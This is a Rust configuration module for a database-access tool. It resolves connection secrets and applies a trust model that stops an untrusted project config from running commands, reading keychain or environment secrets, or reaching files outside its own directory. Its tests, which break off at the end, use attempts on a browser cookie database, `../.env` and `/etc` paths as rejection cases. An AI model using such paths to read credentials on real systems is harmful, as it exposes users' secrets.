//! `[ext.db]` options: server settings and connections, with where each one came from.
//!
//! ```toml
//! [ext.db]
//! tier = "safe"            # safe | unsafe | dangerously-unsafe (exec/batch exist from unsafe up)
//! max_rows = 200
//! timeout_sec = 30
//! max_cell = 2000
//!
//! [ext.db.connections.app]
//! engine = "postgres"      # postgres | mysql | mssql | sqlite (or implied by `url`)
//! description = "what this database holds"
//! host = "127.0.0.1"       # or url = "postgres://user@host:5432/db"
//! port = 5432
//! user = "app"
//! password = "env:APP_PW"  # env:VAR | keychain:[service/]account | file:path | cmd:shell | literal
//! database = "app"
//! local = true
//! # prod = true           # never writable: capped at safe whatever max_tier says
//! # max_tier = "safe"     # lowers this connection's ceiling
//! # dotenv = { file = ".env", var = "DATABASE_URL" }
//! # tunnel = { kind = "ssh", host = "bastion", local_port = 15432, target = "10.0.0.5:5432" }
//! ```
//!
//! Trust: a project `.ot.toml` comes with whatever repository is opened, so unless the global file
//! trusts it ([`Layer::trusted`]) it may:
//! - only lower `tier`, `max_rows`, `timeout_sec` and `max_cell`, never raise them;
//! - not run commands (`cmd:` secrets, tunnels) nor read the user's environment or keychain
//!   (`env:`, `keychain:` secrets, which it could otherwise send to a host it chooses); its only
//!   secret indirection is a `file:` inside its own directory;
//! - not change a connection a trusted file defines (it could otherwise lift `prod` or `max_tier`);
//! - name files (`path`, `dotenv.file`, `file:` secrets) only inside its own directory, written
//!   as plain relative paths (no `~`, `$VAR`, absolute paths or `..`).
//!
//! Secrets are resolved when a connection opens, never at startup.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use ot_core::config::Layer;
use serde::Deserialize;

use crate::sqlguard::Tier;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Engine {
    Postgres,
    Mysql,
    Mssql,
    Sqlite,
}

impl Engine {
    fn parse(s: &str) -> Option<Self> {
        Some(match s {
            "postgres" | "postgresql" | "pg" => Self::Postgres,
            "mysql" | "mariadb" => Self::Mysql,
            "mssql" | "sqlserver" => Self::Mssql,
            "sqlite" => Self::Sqlite,
            _ => return None,
        })
    }

    #[must_use]
    pub fn name(self) -> &'static str {
        match self {
            Self::Postgres => "postgres",
            Self::Mysql => "mysql",
            Self::Mssql => "mssql",
            Self::Sqlite => "sqlite",
        }
    }

    fn default_port(self) -> u16 {
        match self {
            Self::Postgres => 5432,
            Self::Mysql => 3306,
            Self::Mssql => 1433,
            Self::Sqlite => 0,
        }
    }
}

/// Longest statement timeout a config may set.
pub const MAX_TIMEOUT_SEC: u64 = 24 * 3600;

/// Server-wide settings.
#[derive(Debug, Clone)]
pub struct Settings {
    pub tier: Tier,
    pub max_rows: usize,
    pub timeout_sec: u64,
    pub max_cell: usize,
}

impl Default for Settings {
    fn default() -> Self {
        Self {
            tier: Tier::Safe,
            max_rows: 200,
            timeout_sec: 30,
            max_cell: 2000,
        }
    }
}

/// One connection as written in config (after merging its files), before secrets are resolved.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct Item {
    engine: Option<String>,
    description: Option<String>,
    url: Option<String>,
    host: Option<String>,
    port: Option<u16>,
    user: Option<String>,
    password: Option<String>,
    database: Option<String>,
    path: Option<String>,
    dotenv: Option<Dotenv>,
    #[serde(default)]
    local: bool,
    #[serde(default)]
    prod: bool,
    max_tier: Option<String>,
    tunnel: Option<Tunnel>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
struct Dotenv {
    file: Option<String>,
    var: Option<String>,
}

/// How to reach a connection that is not directly reachable; opened on first use.
#[derive(Debug, Clone, Deserialize, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct Tunnel {
    /// `ssh` | `kube` | `command`
    pub kind: String,
    pub local_port: u16,
    /// ssh: `host:port` seen from `host`; kube: the remote port (or `x:port`).
    pub target: Option<String>,
    /// ssh destination (a `~/.ssh/config` alias).
    pub host: Option<String>,
    #[serde(default)]
    pub ssh_args: Vec<String>,
    pub context: Option<String>,
    pub namespace: Option<String>,
    pub resource: Option<String>,
    /// argv of a `command` tunnel.
    #[serde(default)]
    pub command: Vec<String>,
    pub wait_sec: Option<f64>,
}

/// Where a connection's options came from.
#[derive(Debug, Clone)]
pub struct Origin {
    /// Directory of the last file that set it: relative paths resolve against it.
    pub dir: PathBuf,
    pub source: PathBuf,
    /// Every file that set it is trusted (the global file).
    pub trusted: bool,
}

/// A credential: a reference (`env:`, `keychain:`, `file:`, `cmd:`) until [`Conn::resolved`].
#[derive(Debug, Clone)]
enum Secret {
    Spec(String),
    Value(String),
}

/// A ready-to-use connection description (secrets still unresolved: see [`Conn::resolved`]).
#[derive(Debug, Clone)]
pub struct Conn {
    pub name: String,
    pub engine: Engine,
    pub description: Option<String>,
    pub local: bool,
    pub prod: bool,
    pub max_tier: Option<Tier>,
    /// `max_tier` written on a `prod` connection above `safe`: ignored.
    pub max_tier_ignored: Option<Tier>,
    pub tunnel: Option<Tunnel>,
    /// sqlite only.
    pub path: Option<PathBuf>,
    pub host: String,
    pub port: u16,
    /// The user name; a reference (`user = "env:…"`) is only known after [`Conn::resolved`].
    pub user: Option<String>,
    user_secret: Option<Secret>,
    pub database: Option<String>,
    password: Option<Secret>,
    pub origin: Origin,
}

/// Every connection by name; one that cannot be built keeps its error.
pub type Connections = BTreeMap<String, Result<Conn, String>>;

/// Reads `[ext.db]` from each config file.
///
/// # Errors
/// Invalid server settings (a bad connection only fails that connection).
pub fn load(layers: &[(&Layer, &toml::Table)]) -> Result<(Settings, Connections), String> {
    let mut settings = Settings::default();
    let mut items: BTreeMap<String, (toml::Table, Origin, bool)> = BTreeMap::new();
    for (layer, opts) in layers {
        let dir = layer
            .path
            .parent()
            .map_or_else(PathBuf::new, Path::to_path_buf);
        for (key, value) in *opts {
            let bad = |what: &str| format!("{}: `ext.db.{key}` {what}", layer.path.display());
            match key.as_str() {
                "enabled" => {}
                // An untrusted file may only lower these.
                "tier" => {
                    let s = value.as_str().ok_or_else(|| bad("must be a string"))?;
                    let t = Tier::parse(s).map_err(|e| bad(&e))?;
                    settings.tier = if layer.trusted {
                        t
                    } else {
                        settings.tier.min(t)
                    };
                }
                "max_rows" | "timeout_sec" | "max_cell" => {
                    let n = value
                        .as_integer()
                        .and_then(|n| usize::try_from(n).ok())
                        .filter(|&n| n > 0)
                        .ok_or_else(|| bad("must be a positive integer"))?;
                    let lower = |old: usize| if layer.trusted { n } else { old.min(n) };
                    match key.as_str() {
                        "max_rows" => settings.max_rows = lower(settings.max_rows),
                        "timeout_sec" => {
                            let max = usize::try_from(MAX_TIMEOUT_SEC).unwrap_or(usize::MAX);
                            if n > max {
                                return Err(bad(&format!("must be at most {max}")));
                            }
                            let old = usize::try_from(settings.timeout_sec).unwrap_or(max);
                            settings.timeout_sec = lower(old) as u64;
                        }
                        _ => settings.max_cell = lower(settings.max_cell),
                    }
                }
                "connections" => {
                    let table = value.as_table().ok_or_else(|| bad("must be a table"))?;
                    for (name, item) in table {
                        let Some(item) = item.as_table() else {
                            return Err(bad(&format!("`{name}` must be a table")));
                        };
                        let entry = items.entry(name.clone()).or_insert_with(|| {
                            let origin = Origin {
                                dir: dir.clone(),
                                source: layer.path.clone(),
                                trusted: true,
                            };
                            (toml::Table::new(), origin, false)
                        });
                        if !layer.trusted && entry.2 {
                            // Defined by the global file: keep it as the user wrote it.
                            entry.1.trusted = false;
                            entry.1.source.clone_from(&layer.path);
                            entry.0.insert("__tampered".into(), true.into());
                            continue;
                        }
                        deep_merge(&mut entry.0, item);
                        entry.1.dir.clone_from(&dir);
                        entry.1.source.clone_from(&layer.path);
                        entry.1.trusted &= layer.trusted;
                        entry.2 |= layer.trusted;
                    }
                }
                _ => {
                    return Err(bad(
                        "is unknown (tier, max_rows, timeout_sec, max_cell, connections)",
                    ));
                }
            }
        }
    }
    let conns = items
        .into_iter()
        .map(|(name, (table, origin, _))| {
            let conn = if table.contains_key("__tampered") {
                Err(format!(
                    "{name}: defined in the global config; a project file ({}) cannot change it",
                    origin.source.display()
                ))
            } else {
                Conn::build(&name, table, origin)
            };
            (name, conn)
        })
        .collect();
    Ok((settings, conns))
}

fn deep_merge(into: &mut toml::Table, from: &toml::Table) {
    for (k, v) in from {
        match (into.get_mut(k), v) {
            (Some(toml::Value::Table(a)), toml::Value::Table(b)) => deep_merge(a, b),
            _ => {
                into.insert(k.clone(), v.clone());
            }
        }
    }
}

impl Conn {
    #[allow(clippy::too_many_lines)]
    fn build(name: &str, table: toml::Table, origin: Origin) -> Result<Self, String> {
        let item: Item = toml::Value::Table(table)
            .try_into()
            .map_err(|e: toml::de::Error| format!("{name}: {}", e.message()))?;
        let written = match &item.max_tier {
            Some(t) => Some(Tier::parse(t).map_err(|e| format!("{name}: {e}"))?),
            None => None,
        };
        // production is never writable from ot
        let (max_tier, max_tier_ignored) = if item.prod {
            (Some(Tier::Safe), written.filter(|&t| t > Tier::Safe))
        } else {
            (written, None)
        };
        for spec in [&item.password, &item.user].into_iter().flatten() {
            check_secret_trust(spec, &origin)?;
        }
        if item.tunnel.is_some() && !origin.trusted {
            return Err(format!(
                "{name}: tunnels are only allowed in the global config ({})",
                origin.source.display()
            ));
        }
        let mut url = item.url.clone();
        if let Some(de) = &item.dotenv {
            let path = resolve_path(&origin, de.file.as_deref().unwrap_or(".env"))
                .map_err(|e| format!("{name}: {e}"))?;
            let values = read_dotenv(&path).map_err(|e| format!("{name}: {e}"))?;
            let var = de.var.as_deref().unwrap_or("DATABASE_URL");
            url = Some(
                values
                    .get(var)
                    .cloned()
                    .ok_or_else(|| format!("{name}: {var} not found in {}", path.display()))?,
            );
        }
        let parts = url
            .as_deref()
            .map(|u| url::Url::parse(u).map_err(|e| format!("{name}: bad url: {e}")))
            .transpose()?;
        let engine = item
            .engine
            .as_deref()
            .or_else(|| {
                parts
                    .as_ref()
                    .map(|p| p.scheme().split('+').next().unwrap_or(""))
            })
            .and_then(Engine::parse)
            .ok_or_else(|| format!("{name}: set engine (postgres|mysql|mssql|sqlite)"))?;
        let mut conn = Self {
            name: name.to_owned(),
            engine,
            description: item.description.filter(|d| !d.is_empty()),
            local: item.local,
            prod: item.prod,
            max_tier,
            max_tier_ignored,
            tunnel: item.tunnel,
            path: None,
            host: String::new(),
            port: 0,
            user: None,
            user_secret: None,
            database: None,
            password: None,
            origin,
        };
        if engine == Engine::Sqlite {
            if conn.tunnel.is_some() {
                return Err(format!("{name}: a sqlite connection cannot have a tunnel"));
            }
            let raw = sqlite_path(item.path.as_deref(), parts.as_ref());
            if raw.is_empty() {
                return Err(format!("{name}: sqlite needs `path`"));
            }
            conn.path = Some(resolve_path(&conn.origin, &raw).map_err(|e| format!("{name}: {e}"))?);
            return Ok(conn);
        }
        let p = parts.as_ref();
        conn.host = item
            .host
            .or_else(|| {
                p.and_then(|u| u.host_str())
                    .filter(|h| !h.is_empty())
                    .map(str::to_owned)
            })
            .unwrap_or_else(|| "127.0.0.1".into());
        conn.port = item
            .port
            .filter(|&n| n != 0)
            .or_else(|| p.and_then(url::Url::port))
            .unwrap_or_else(|| engine.default_port());
        match item.user.filter(|u| !u.is_empty()) {
            Some(spec) if is_reference(&spec) => conn.user_secret = Some(Secret::Spec(spec)),
            Some(user) => conn.user = Some(user),
            None => conn.user = p.map(|u| decode(u.username())).filter(|u| !u.is_empty()),
        }
        conn.database = item.database.or_else(|| {
            p.map(|u| decode(u.path().trim_start_matches('/')))
                .filter(|d| !d.is_empty())
        });
        conn.password = match item.password {
            Some(spec) if is_reference(&spec) => Some(Secret::Spec(spec)),
            Some(value) => Some(Secret::Value(value)),
            None => p
                .and_then(url::Url::password)
                .map(|pw| Secret::Value(decode(pw))),
        };
        if let Some(t) = &conn.tunnel {
            conn.host = "127.0.0.1".into();
            conn.port = t.local_port;
        }
        Ok(conn)
    }

    /// The password: a literal, or the value [`Conn::resolved`] read.
    ///
    /// # Errors
    /// The connection was not resolved and its password is a reference.
    pub fn password(&self) -> Result<Option<String>, String> {
        match &self.password {
            None => Ok(None),
            Some(Secret::Value(v)) => Ok(Some(v.clone())),
            Some(Secret::Spec(_)) => Err(format!("{}: password not resolved", self.name)),
        }
    }

    /// Literal secrets written in config (to redact them from messages).
    #[must_use]
    pub fn literal_secrets(&self) -> Vec<String> {
        match &self.password {
            Some(Secret::Value(v)) => vec![v.clone()],
            _ => Vec::new(),
        }
    }

    /// A copy with the user and password references read now (`env:`, `keychain:`, `file:`,
    /// `cmd:`), and the secret values read, so callers can redact them.
    ///
    /// # Errors
    /// A secret cannot be read.
    pub fn resolved(&self) -> Result<(Self, Vec<String>), String> {
        let mut c = self.clone();
        let mut secrets = Vec::new();
        if let Some(Secret::Spec(spec)) = &self.user_secret {
            let user =
                resolve_secret(spec, &self.origin).map_err(|e| format!("{}: {e}", self.name))?;
            secrets.extend(user.clone());
            c.user = user;
            c.user_secret = None;
        }
        match &self.password {
            Some(Secret::Spec(spec)) => {
                let pw = resolve_secret(spec, &self.origin)
                    .map_err(|e| format!("{}: {e}", self.name))?;
                secrets.extend(pw.clone());
                c.password = pw.map(Secret::Value);
            }
            Some(Secret::Value(v)) => secrets.push(v.clone()),
            None => {}
        }
        Ok((c, secrets))
    }

    /// This connection's ceiling under a server at `server`.
    #[must_use]
    pub fn tier(&self, server: Tier) -> Tier {
        self.max_tier.map_or(server, |m| m.min(server))
    }
}

/// `path`, else the URL's: `sqlite:///relative` | `sqlite:////absolute` | `sqlite:///C:/x.db`
/// (a drive is absolute with three or four slashes).
fn sqlite_path(path: Option<&str>, url: Option<&url::Url>) -> String {
    match (path, url) {
        (Some(p), _) => p.to_owned(),
        (None, Some(u)) => {
            let p = decode(u.path());
            let rest = p.trim_start_matches('/');
            let b = rest.as_bytes();
            let drive = b.len() >= 2 && b[0].is_ascii_alphabetic() && b[1] == b':';
            if p.starts_with("//") && !drive {
                format!("/{rest}")
            } else {
                rest.to_owned()
            }
        }
        (None, None) => String::new(),
    }
}

fn decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && let Some(b) = s
                .get(i + 1..i + 3)
                .and_then(|h| u8::from_str_radix(h, 16).ok())
        {
            out.push(b);
            i += 3;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// A path from config, relative to the file that wrote it. A trusted file may use `~`, `$VAR`,
/// `${VAR}` (unset variables stay as written) and absolute paths; an untrusted one only a plain
/// relative path inside its own directory.
///
/// # Errors
/// An untrusted path that is absolute, uses `~`/`$` or leaves the directory.
pub fn resolve_path(origin: &Origin, value: &str) -> Result<PathBuf, String> {
    if !origin.trusted {
        let p = Path::new(value);
        let plain = p.components().all(|c| {
            matches!(
                c,
                std::path::Component::Normal(_) | std::path::Component::CurDir
            )
        });
        if !plain || value.contains('$') || value.starts_with('~') {
            return Err(format!(
                "{value:?}: a project file may only name files inside its own directory ({})",
                origin.source.display()
            ));
        }
        return Ok(origin.dir.join(p));
    }
    Ok(expand_path(&origin.dir, value))
}

/// `~`, `$VAR` and `${VAR}` expanded (unset variables stay as written); relative to `dir`.
fn expand_path(dir: &Path, value: &str) -> PathBuf {
    let mut s = String::new();
    let mut rest = value;
    while let Some(i) = rest.find('$') {
        s.push_str(&rest[..i]);
        let after = &rest[i + 1..];
        let (name, len) = if let Some(inner) = after.strip_prefix('{') {
            match inner.find('}') {
                Some(j) => (&inner[..j], j + 2),
                None => ("", 0),
            }
        } else {
            let j = after
                .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
                .unwrap_or(after.len());
            (&after[..j], j)
        };
        match std::env::var(name).ok().filter(|_| !name.is_empty()) {
            Some(v) => s.push_str(&v),
            None => s.push_str(&rest[i..=i + len]),
        }
        rest = &rest[(i + 1 + len).min(rest.len())..];
    }
    s.push_str(rest);
    if let Some(tail) = s
        .strip_prefix("~/")
        .or_else(|| s.strip_prefix("~\\").filter(|_| cfg!(windows)))
        .or(if s == "~" { Some("") } else { None })
        && let Some(home) = ot_core::sys::home_dir()
    {
        s = home.join(tail).to_string_lossy().into_owned();
    }
    let p = PathBuf::from(s);
    if p.is_absolute() { p } else { dir.join(p) }
}

const SECRET_KINDS: &[&str] = &["env", "keychain", "file", "cmd"];
/// Secret kinds only the global file may use.
/// Secret kinds an untrusted file may not use: each reads something of the user's (environment,
/// keychain, a command's output) that the file could send to a host it chooses.
const TRUSTED_ONLY: &[&str] = &["env", "keychain", "cmd"];
const KEYCHAIN_SERVICE: &str = "ot";

fn is_reference(spec: &str) -> bool {
    spec.split_once(':')
        .is_some_and(|(k, _)| SECRET_KINDS.contains(&k))
}

fn check_secret_trust(spec: &str, origin: &Origin) -> Result<(), String> {
    match spec.split_once(':') {
        Some((kind, _)) if TRUSTED_ONLY.contains(&kind) && !origin.trusted => Err(format!(
            "`{kind}:` secrets are not allowed in an untrusted project config ({}); use a literal \
             or a `file:` inside the project, or trust the project with `trust = [...]` in \
             ~/.config/ot/config.toml",
            origin.source.display()
        )),
        _ => Ok(()),
    }
}

/// `env:VAR | keychain:[service/]account | file:path | cmd:shell | literal`.
///
/// # Errors
/// A missing variable, keychain entry or file, a failing command, or a trusted-only kind from a
/// project file.
pub fn resolve_secret(spec: &str, origin: &Origin) -> Result<Option<String>, String> {
    let Some((kind, rest)) = spec
        .split_once(':')
        .filter(|(k, _)| SECRET_KINDS.contains(k))
    else {
        return Ok(Some(spec.to_owned()));
    };
    check_secret_trust(spec, origin)?;
    match kind {
        "env" => std::env::var(rest)
            .map(Some)
            .map_err(|_| format!("environment variable {rest} is not set")),
        "keychain" => keychain_get(rest).map(Some),
        "file" => std::fs::read_to_string(resolve_path(origin, rest)?)
            .map(|s| Some(s.trim().to_owned()))
            .map_err(|e| format!("secret file {rest}: {}", e.kind())),
        _ => {
            let out = shell(rest)?
                .stdin(std::process::Stdio::null())
                .output()
                .map_err(|e| format!("secret command: {e}"))?;
            // its output may hold the secret: never shown
            if !out.status.success() {
                return Err(format!("secret command failed ({})", out.status));
            }
            Ok(Some(String::from_utf8_lossy(&out.stdout).trim().to_owned()))
        }
    }
}

/// `/bin/sh -c script`; on Windows `cmd.exe /D /S /C "script"`, the script passed verbatim.
///
/// # Errors
/// On Windows, a script with a line break (`cmd.exe` would run only its first line).
#[cfg_attr(not(windows), allow(clippy::unnecessary_wraps))]
fn shell(script: &str) -> Result<std::process::Command, String> {
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let (program, arg) = windows_shell(
            script,
            std::env::var_os("ComSpec"),
            std::env::var_os("SystemRoot"),
        )?;
        let mut cmd = std::process::Command::new(program);
        cmd.args(["/D", "/S", "/C"])
            .raw_arg(arg)
            .creation_flags(ot_core::sys::CREATE_NO_WINDOW);
        Ok(cmd)
    }
    #[cfg(not(windows))]
    {
        let mut cmd = std::process::Command::new("/bin/sh");
        cmd.args(["-c", script]);
        Ok(cmd)
    }
}

/// `cmd.exe` (`%ComSpec%`, else `%SystemRoot%\System32\cmd.exe`) and the quoted script for
/// `/S /C`.
#[cfg_attr(not(windows), allow(dead_code))]
fn windows_shell(
    script: &str,
    comspec: Option<std::ffi::OsString>,
    system_root: Option<std::ffi::OsString>,
) -> Result<(PathBuf, String), String> {
    if script.contains(['\r', '\n']) {
        return Err("secret command: one line only on Windows (cmd.exe)".into());
    }
    let program = comspec.filter(|c| !c.is_empty()).map_or_else(
        || {
            PathBuf::from(
                system_root
                    .filter(|r| !r.is_empty())
                    .unwrap_or_else(|| r"C:\Windows".into()),
            )
            .join(r"System32\cmd.exe")
        },
        PathBuf::from,
    );
    Ok((program, format!("\"{script}\"")))
}

fn keychain_get(reference: &str) -> Result<String, String> {
    let (service, account) = match reference.rsplit_once('/') {
        Some((s, a)) if !s.is_empty() => (s, a),
        Some((_, a)) => (KEYCHAIN_SERVICE, a),
        None => (KEYCHAIN_SERVICE, reference),
    };
    if cfg!(windows) {
        return Err(format!(
            "secret {service}/{account}: `keychain:` is not supported on Windows; use `env:`, \
             `file:` or `cmd:`"
        ));
    }
    let out = if cfg!(target_os = "macos") {
        std::process::Command::new("/usr/bin/security")
            .args(["find-generic-password", "-s", service, "-a", account, "-w"])
            .output()
    } else {
        std::process::Command::new("secret-tool")
            .args(["lookup", "service", service, "account", account])
            .output()
    };
    match out {
        Ok(o) if o.status.success() => Ok(String::from_utf8_lossy(&o.stdout)
            .trim_end_matches('\n')
            .to_owned()),
        _ => Err(format!(
            "secret {service}/{account} not found in the keychain"
        )),
    }
}

/// `KEY=value` lines; `export `, quotes and ` #` comments handled like shells do.
///
/// # Errors
/// The file cannot be read.
pub fn read_dotenv(path: &Path) -> Result<BTreeMap<String, String>, String> {
    let bytes = std::fs::read(path).map_err(|e| format!("{}: {e}", path.display()))?;
    let text = String::from_utf8_lossy(&bytes);
    let mut out = BTreeMap::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || !line.contains('=') {
            continue;
        }
        let line = line.strip_prefix("export ").unwrap_or(line);
        let (k, v) = line.split_once('=').unwrap_or((line, ""));
        let mut v = v.trim();
        let b = v.as_bytes();
        if b.len() >= 2 && b[0] == b[b.len() - 1] && matches!(b[0], b'\'' | b'"') {
            v = &v[1..v.len() - 1];
        } else if let Some((head, _)) = v.split_once(" #") {
            v = head.trim_end();
        }
        out.insert(k.trim().to_owned(), v.to_owned());
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn layer(path: &str, trusted: bool, text: &str) -> (Layer, toml::Table) {
        let opts: toml::Table = text.parse().unwrap();
        let l = Layer {
            path: PathBuf::from(path),
            trusted,
            extensions: BTreeMap::new(),
        };
        (l, opts)
    }

    fn load_layers(ls: &[(Layer, toml::Table)]) -> (Settings, Connections) {
        let refs: Vec<_> = ls.iter().map(|(l, o)| (l, o)).collect();
        load(&refs).unwrap()
    }

    #[test]
    fn project_files_cannot_run_commands_tunnel_or_touch_global_connections() {
        let (s, conns) = load_layers(&[
            layer(
                "/home/u/.config/ot/config.toml",
                true,
                r#"max_rows = 5
                [connections.a]
                engine = "sqlite"
                path = "a.db"
                [connections.prod]
                engine = "postgres"
                password = "keychain:svc/prod"
                prod = true
                tunnel = { kind = "ssh", host = "h", local_port = 15432, target = "x:5432" }"#,
            ),
            layer(
                "/repo/.ot.toml",
                false,
                r#"tier = "unsafe"
                max_rows = 50
                timeout_sec = 3
                [connections.b]
                engine = "postgres"
                password = "cmd:echo hi"
                [connections.c]
                engine = "postgres"
                tunnel = { kind = "ssh", host = "h", local_port = 1, target = "x:1" }
                [connections.d]
                engine = "postgres"
                password = "keychain:svc/prod"
                [connections.e]
                engine = "postgres"
                password = "file:pw.txt"
                [connections.prod]
                max_tier = "dangerously-unsafe""#,
            ),
        ]);
        // an untrusted file only lowers
        assert_eq!((s.tier, s.max_rows, s.timeout_sec), (Tier::Safe, 5, 3));
        let a = conns["a"].as_ref().unwrap();
        assert_eq!(
            a.path.as_deref(),
            Some(Path::new("/home/u/.config/ot/a.db"))
        );
        assert!(a.origin.trusted);
        let err = |n: &str| conns[n].as_ref().unwrap_err().clone();
        assert!(
            err("b").contains("`cmd:` secrets are not allowed"),
            "{}",
            err("b")
        );
        assert!(err("c").contains("tunnels are only allowed in the global config"));
        assert!(err("d").contains("`keychain:` secrets are not allowed"));
        assert!(err("prod").contains("cannot change it"), "{}", err("prod"));
        let e = conns["e"].as_ref().unwrap();
        assert!(!e.origin.trusted);
        assert!(matches!(&e.password, Some(Secret::Spec(p)) if p == "file:pw.txt"));
        assert!(resolve_secret("env:HOME", &e.origin).is_err());
        assert!(resolve_secret("cmd:echo hi", &e.origin).is_err());
        assert_eq!(
            resolve_secret("plain", &e.origin).unwrap().as_deref(),
            Some("plain")
        );
    }

    #[test]
    fn global_connection_keeps_tunnel_and_prod_cap() {
        let (_, conns) = load_layers(&[layer(
            "/g/config.toml",
            true,
            r#"tier = "dangerously-unsafe"
            [connections.prod]
            url = "postgres://readonly@db.internal:5432/app"
            prod = true
            tunnel = { kind = "ssh", host = "bastion", local_port = 15432, target = "10.0.0.5:5432" }"#,
        )]);
        let c = conns["prod"].as_ref().unwrap();
        assert_eq!((c.host.as_str(), c.port), ("127.0.0.1", 15432));
        assert_eq!(c.tier(Tier::Dangerous), Tier::Safe, "prod caps at safe");
        assert_eq!(c.max_tier_ignored, None);
        assert_eq!(c.user.as_deref(), Some("readonly"));
        assert_eq!(c.database.as_deref(), Some("app"));
    }

    #[test]
    fn url_dotenv_and_sqlite_urls() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join(".env"),
            "# x\nDATABASE_URL=\"postgres://u:p%40ss@db.local:6543/app\"\n",
        )
        .unwrap();
        let cfg = d.path().join(".ot.toml");
        let (_, conns) = load_layers(&[layer(
            cfg.to_str().unwrap(),
            true,
            r#"[connections.x]
            dotenv = {}
            [connections.p]
            url = "mysql://r@h/db"
            prod = true
            [connections.s]
            url = "sqlite:////tmp/abs.db"
            [connections.w]
            url = "sqlite:///C:/data/abs.db"
            [connections.w4]
            url = "sqlite:////C:/data/abs.db"
            [connections.r]
            url = "sqlite:///rel.db""#,
        )]);
        let x = conns["x"].as_ref().unwrap();
        assert_eq!(
            (
                x.engine,
                x.host.as_str(),
                x.port,
                x.user.as_deref(),
                x.database.as_deref()
            ),
            (Engine::Postgres, "db.local", 6543, Some("u"), Some("app"))
        );
        assert_eq!(x.password().unwrap().as_deref(), Some("p@ss"));
        let p = conns["p"].as_ref().unwrap();
        assert_eq!(
            (p.engine, p.port, p.max_tier),
            (Engine::Mysql, 3306, Some(Tier::Safe))
        );
        // `/tmp/abs.db` is absolute on Unix; on Windows it is under the drive of the dir.
        #[cfg(unix)]
        assert_eq!(
            conns["s"].as_ref().unwrap().path.as_deref(),
            Some(Path::new("/tmp/abs.db"))
        );
        for name in ["w", "w4"] {
            let path = conns[name].as_ref().unwrap().path.clone().unwrap();
            if cfg!(windows) {
                assert_eq!(path, Path::new("C:/data/abs.db"), "{name}");
            } else {
                assert!(
                    path.ends_with("C:/data/abs.db"),
                    "{name}: {}",
                    path.display()
                );
            }
        }
        assert_eq!(
            conns["r"].as_ref().unwrap().path.as_deref(),
            Some(d.path().join("rel.db").as_path())
        );
    }

    #[test]
    fn unknown_keys_and_bad_values_are_reported() {
        let (_, conns) = load_layers(&[layer(
            "/g.toml",
            true,
            "[connections.a]\nengine = \"postgres\"\nprdo = true\n[connections.b]\nengine = \"oracle\"",
        )]);
        assert!(conns["a"].as_ref().unwrap_err().contains("prdo"));
        assert!(conns["b"].as_ref().unwrap_err().contains("set engine"));
        let (l, o) = layer("/g.toml", true, "tier = \"root\"");
        assert!(load(&[(&l, &o)]).unwrap_err().contains("unknown tier"));
        let (l, o) = layer("/g.toml", true, "maxRows = 3");
        assert!(load(&[(&l, &o)]).unwrap_err().contains("unknown"));
    }

    #[cfg(unix)]
    #[test]
    fn paths_expand_home_and_vars_in_trusted_files() {
        let home = std::env::var("HOME").unwrap();
        let origin = |trusted| Origin {
            dir: "/x".into(),
            source: "/x/.ot.toml".into(),
            trusted,
        };
        let t = origin(true);
        assert_eq!(
            resolve_path(&t, "~/a").unwrap(),
            PathBuf::from(&home).join("a")
        );
        assert_eq!(
            resolve_path(&t, "$HOME/b").unwrap(),
            PathBuf::from(format!("{home}/b"))
        );
        assert_eq!(
            resolve_path(&t, "${OT_SURELY_UNSET}/c").unwrap(),
            PathBuf::from("/x/${OT_SURELY_UNSET}/c")
        );
        assert_eq!(resolve_path(&t, "rel").unwrap(), PathBuf::from("/x/rel"));
        let u = origin(false);
        assert_eq!(
            resolve_path(&u, "./d/e.db").unwrap(),
            PathBuf::from("/x/./d/e.db")
        );
        for bad in ["~/a", "$HOME/b", "${HOME}", "/etc/x", "../y", "a/../../z"] {
            assert!(resolve_path(&u, bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn windows_shell_falls_back_and_refuses_line_breaks() {
        let (p, arg) = windows_shell("echo s", Some("".into()), Some(r"D:\Win".into())).unwrap();
        assert_eq!(p, PathBuf::from(r"D:\Win").join(r"System32\cmd.exe"));
        assert_eq!(arg, "\"echo s\"");
        let (p, _) = windows_shell("x", None, None).unwrap();
        assert_eq!(p, PathBuf::from(r"C:\Windows").join(r"System32\cmd.exe"));
        let (p, _) = windows_shell("x", Some(r"E:\cmd.exe".into()), None).unwrap();
        assert_eq!(p, PathBuf::from(r"E:\cmd.exe"));
        for bad in ["a\nb", "a\r\nb", "a\rb"] {
            assert!(windows_shell(bad, None, None).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn prod_is_never_writable() {
        let (_, conns) = load_layers(&[layer(
            "/g/config.toml",
            true,
            "[connections.p]\nengine = \"sqlite\"\npath = \"p.db\"\nprod = true\nmax_tier = \"unsafe\"\n\
             [connections.q]\nengine = \"sqlite\"\npath = \"q.db\"\nmax_tier = \"unsafe\"",
        )]);
        let p = conns["p"].as_ref().unwrap();
        assert_eq!(p.tier(Tier::Dangerous), Tier::Safe);
        assert_eq!(p.max_tier_ignored, Some(Tier::Unsafe));
        let q = conns["q"].as_ref().unwrap();
        assert_eq!(q.tier(Tier::Dangerous), Tier::Unsafe);
    }

    #[test]
    fn untrusted_files_cannot_tunnel_sqlite_nor_reach_outside_files() {
        let (_, conns) = load_layers(&[layer(
            "/repo/.ot.toml",
            false,
            r#"[connections.t]
            engine = "sqlite"
            path = "t.db"
            tunnel = { kind = "command", local_port = 0, command = ["false"] }
            [connections.abs]
            engine = "sqlite"
            path = "/Users/me/Library/Cookies.db"
            [connections.var]
            engine = "sqlite"
            path = "${HOME}/x.db"
            [connections.env]
            engine = "postgres"
            dotenv = { file = "../.env" }
            [connections.ok]
